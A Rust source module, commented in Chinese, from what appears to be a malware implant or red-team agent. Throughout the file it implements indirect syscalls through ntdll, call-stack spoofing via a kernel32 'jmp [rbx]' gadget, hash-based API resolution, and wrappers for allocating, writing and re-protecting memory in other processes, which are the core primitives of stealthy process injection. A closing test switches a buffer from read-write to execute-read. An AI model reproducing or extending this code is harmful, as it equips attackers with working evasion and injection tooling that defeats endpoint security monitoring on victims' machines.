//! 统一原生调用出口。
//!
//! 高信号内存操作优先走 [`crate::syscall`] 的间接 syscall 路径（SSN + ntdll
//! 内 `syscall` 指令），表未初始化或调用失败时回落同语义的 Win32 API，
//! 保证 agent 在 ntdll 布局异常的环境下不会直接崩溃/失联。
//!
//! 本模块只封装「语义与 Win32 等价」的调用：调用方仍按 Win32 约定使用
//! 指针、长度与保护位。间接 syscall 返回 NTSTATUS，成功判定用
//! [`crate::syscall::nt_success`]。

use std::ffi::c_void;

/// 初始化间接 syscall 表与调用栈伪造引擎。幂等；失败只降级不阻断。
pub fn init() -> bool {
    #[cfg(all(windows, target_arch = "x86_64"))]
    {
        imp::init_spoof_gadget();
        match crate::syscall::init() {
            Ok(()) => true,
            Err(error) => {
                tracing::warn!(%error, "间接 syscall 表初始化失败，回落 Win32 API");
                false
            }
        }
    }
    #[cfg(not(all(windows, target_arch = "x86_64")))]
    {
        false
    }
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[allow(unsafe_code, clippy::not_unsafe_ptr_arg_deref)]
mod imp {
    use super::*;
    use std::sync::OnceLock;

    use windows_sys::Win32::Foundation::HANDLE;
    use windows_sys::Win32::System::Memory::{
        MEM_COMMIT, MEM_RELEASE, MEM_RESERVE, PAGE_READWRITE,
    };

    /// `kernel32.dll` 内 `jmp [rbx]` gadget 的地址；初始化成功后才有值。
    static SPOOF_GADGET: OnceLock<u64> = OnceLock::new();

    /// 解析 kernel32 的基址与映像大小，建立调用栈伪造用的 gadget 缓存。
    pub(super) fn init_spoof_gadget() {
        let Some(base) = crate::dynapi::module_base(crate::dynapi::Module::Kernel32) else {
            return;
        };
        // SAFETY: kernel32 是进程常驻模块；仅读取已映射的 PE 头。
        unsafe {
            if *(base as *const u16) != 0x5A4D {
                return;
            }
            let e_lfanew = *(base.add(0x3C) as *const u32) as usize;
            let nt = base.add(e_lfanew);
            if *(nt as *const u32) != 0x0000_4550 {
                return;
            }
            // PE32+ OptionalHeader.SizeOfImage = e_lfanew + 4 + 20 + 56。
            let size_of_image = *(nt.add(0x50) as *const u32) as usize;
            if size_of_image == 0 {
                return;
            }
            if let Ok(engine) = crate::spoof::SpoofEngine::new(base, size_of_image) {
                let _ = SPOOF_GADGET.set(engine.gadget_addr());
            }
        }
    }

    /// 当前进程伪句柄。
    const CURRENT_PROCESS: isize = -1;

    /// 申请 RW 内存；优先间接 syscall，失败回落 `VirtualAlloc(NULL, ..)`。
    pub fn virtual_alloc(size: usize, protect: u32) -> *mut c_void {
        let mut base: *mut c_void = std::ptr::null_mut();
        let mut region = size;
        let status = crate::syscall::nt_allocate_virtual_memory(
            CURRENT_PROCESS,
            &mut base,
            0,
            &mut region,
            MEM_COMMIT | MEM_RESERVE,
            protect,
        );
        if crate::syscall::nt_success(status) && !base.is_null() {
            return base;
        }
        // SAFETY: 参数与 Win32 契约一致；失败返回空指针由调用方处理。
        unsafe {
            crate::dynapi::virtual_alloc(std::ptr::null(), size, MEM_COMMIT | MEM_RESERVE, protect)
        }
    }

    /// 在 `hint` 附近申请内存；优先间接 syscall，失败回落 `VirtualAlloc(hint, ..)`。
    pub fn virtual_alloc_hint(hint: *const c_void, size: usize, protect: u32) -> *mut c_void {
        let mut base = hint as *mut c_void;
        let mut region = size;
        let status = crate::syscall::nt_allocate_virtual_memory(
            CURRENT_PROCESS,
            &mut base,
            0,
            &mut region,
            MEM_COMMIT | MEM_RESERVE,
            protect,
        );
        if crate::syscall::nt_success(status) && !base.is_null() {
            return base;
        }
        // SAFETY: hint 只是偏好地址，内核可忽略。
        unsafe { crate::dynapi::virtual_alloc(hint, size, MEM_COMMIT | MEM_RESERVE, protect) }
    }

    /// 释放虚拟内存；优先间接 syscall，失败回落 `VirtualFree(.., MEM_RELEASE)`。
    pub fn virtual_free(addr: *mut c_void) {
        if addr.is_null() {
            return;
        }
        let mut base = addr;
        let mut size: usize = 0;
        let status = crate::syscall::nt_free_virtual_memory(
            CURRENT_PROCESS,
            &mut base,
            &mut size,
            MEM_RELEASE,
        );
        if crate::syscall::nt_success(status) {
            return;
        }
        // SAFETY: 调用方只释放自己申请过的基址。
        unsafe {
            crate::dynapi::virtual_free(addr, 0, MEM_RELEASE);
        }
    }

    /// 修改本进程内存保护；成功返回原保护位。优先间接 syscall。
    pub fn virtual_protect(addr: *mut c_void, size: usize, new_protect: u32) -> Option<u32> {
        let mut base = addr;
        let mut region = size;
        let mut old: u32 = 0;
        let status = crate::syscall::nt_protect_virtual_memory(
            CURRENT_PROCESS,
            &mut base,
            &mut region,
            new_protect,
            &mut old,
        );
        if crate::syscall::nt_success(status) {
            return Some(old);
        }
        let mut fallback_old: u32 = 0;
        // SAFETY: 参数由调用方按 Win32 契约给出。
        let ok =
            unsafe { crate::dynapi::virtual_protect(addr, size, new_protect, &mut fallback_old) };
        if ok != 0 { Some(fallback_old) } else { None }
    }

    /// 在目标进程申请 RW 内存；优先间接 syscall，失败回落 `VirtualAllocEx`。
    pub fn virtual_alloc_ex(process: isize, size: usize, protect: u32) -> *mut c_void {
        let mut base: *mut c_void = std::ptr::null_mut();
        let mut region = size;
        let status = crate::syscall::nt_allocate_virtual_memory(
            process,
            &mut base,
            0,
            &mut region,
            MEM_COMMIT | MEM_RESERVE,
            protect,
        );
        if crate::syscall::nt_success(status) && !base.is_null() {
            return base;
        }
        // SAFETY: process 是调用方持有的有效进程句柄。
        unsafe {
            crate::dynapi::virtual_alloc_ex(
                process as HANDLE,
                std::ptr::null(),
                size,
                MEM_COMMIT | MEM_RESERVE,
                protect,
            )
        }
    }

    /// 写入目标进程内存；优先间接 syscall，失败回落 `WriteProcessMemory`。
    pub fn write_process_memory(
        process: isize,
        base: *mut c_void,
        buffer: *const c_void,
        size: usize,
    ) -> bool {
        let mut written: usize = 0;
        let status =
            crate::syscall::nt_write_virtual_memory(process, base, buffer, size, &mut written);
        if crate::syscall::nt_success(status) && written == size {
            return true;
        }
        let mut fallback_written: usize = 0;
        // SAFETY: 参数由调用方按 Win32 契约给出。
        let ok = unsafe {
            crate::dynapi::write_process_memory(
                process as HANDLE,
                base,
                buffer,
                size,
                &mut fallback_written,
            )
        };
        ok != 0
    }

    /// 修改目标进程内存保护；优先间接 syscall，失败回落 `VirtualProtectEx`。
    pub fn virtual_protect_ex(
        process: isize,
        addr: *mut c_void,
        size: usize,
        new_protect: u32,
    ) -> bool {
        let mut base = addr;
        let mut region = size;
        let mut old: u32 = 0;
        let status = crate::syscall::nt_protect_virtual_memory(
            process,
            &mut base,
            &mut region,
            new_protect,
            &mut old,
        );
        if crate::syscall::nt_success(status) {
            return true;
        }
        let mut fallback_old: u32 = 0;
        let ok = unsafe {
            crate::dynapi::virtual_protect_ex(
                process as HANDLE,
                addr as *const c_void,
                size,
                new_protect,
                &mut fallback_old,
            )
        };
        ok != 0
    }

    /// `PAGE_READWRITE` 常量转发给非 Windows 调用方时保持一致语义。
    pub const PROTECT_READWRITE: u32 = PAGE_READWRITE;

    /// 带调用栈伪造的 `OpenProcess`：返回真实句柄，失败时回落直接调用。
    pub fn open_process(pid: u32, access: u32) -> HANDLE {
        if let Some(&gadget) = SPOOF_GADGET.get() {
            const OPEN_PROCESS: u64 = crate::strhash::fnv1a64(b"OpenProcess");
            if let Some(target) =
                crate::dynapi::export(crate::dynapi::Module::Kernel32, OPEN_PROCESS)
            {
                // SAFETY: target 是 OpenProcess 的 extern "system" 函数指针；
                // 第 4 个参数被调用方忽略。gadget 来自已映射的 kernel32。
                let handle = unsafe {
                    crate::spoof::spoof_call_4(gadget, target, access as usize, 0, pid as usize, 0)
                } as HANDLE;
                if !handle.is_null() {
                    return handle;
                }
            }
        }
        // SAFETY: 与 OpenProcess 的 Win32 契约一致。
        unsafe { crate::dynapi::open_process(access, 0, pid) }
    }
}

#[cfg(all(windows, target_arch = "x86_64"))]
pub use imp::{
    PROTECT_READWRITE, open_process, virtual_alloc, virtual_alloc_ex, virtual_alloc_hint,
    virtual_free, virtual_protect, virtual_protect_ex, write_process_memory,
};

#[cfg(not(all(windows, target_arch = "x86_64")))]
mod stub {
    use super::*;

    /// 非 Windows 构建：返回空指针，调用方按分配失败处理。
    pub fn virtual_alloc(_size: usize, _protect: u32) -> *mut c_void {
        std::ptr::null_mut()
    }
    pub fn virtual_alloc_hint(_hint: *const c_void, _size: usize, _protect: u32) -> *mut c_void {
        std::ptr::null_mut()
    }
    pub fn virtual_free(_addr: *mut c_void) {}
    pub fn virtual_protect(_addr: *mut c_void, _size: usize, _new_protect: u32) -> Option<u32> {
        None
    }
    pub fn virtual_alloc_ex(_process: isize, _size: usize, _protect: u32) -> *mut c_void {
        std::ptr::null_mut()
    }
    pub fn write_process_memory(
        _process: isize,
        _base: *mut c_void,
        _buffer: *const c_void,
        _size: usize,
    ) -> bool {
        false
    }
    pub fn virtual_protect_ex(
        _process: isize,
        _addr: *mut c_void,
        _size: usize,
        _new_protect: u32,
    ) -> bool {
        false
    }
    pub const PROTECT_READWRITE: u32 = 0x04;
    pub fn open_process(_pid: u32, _access: u32) -> *mut c_void {
        std::ptr::null_mut()
    }
}

#[cfg(not(all(windows, target_arch = "x86_64")))]
pub use stub::{
    PROTECT_READWRITE, open_process, virtual_alloc, virtual_alloc_ex, virtual_alloc_hint,
    virtual_free, virtual_protect, virtual_protect_ex, write_process_memory,
};

#[cfg(all(test, windows, target_arch = "x86_64"))]
mod tests {
    use super::*;

    /// 初始化 syscall 表后，alloc → protect → free 必须全程走通。
    #[test]
    fn indirect_syscall_alloc_protect_free_roundtrip() {
        assert!(init(), "syscall table init must succeed on Windows");
        let ptr = virtual_alloc(4096, 0x04 /* PAGE_READWRITE */);
        assert!(!ptr.is_null(), "virtual_alloc failed");
        let old = virtual_protect(ptr, 4096, 0x20 /* PAGE_EXECUTE_READ */);
        assert!(old.is_some(), "virtual_protect failed");
        virtual_free(ptr);
    }
}
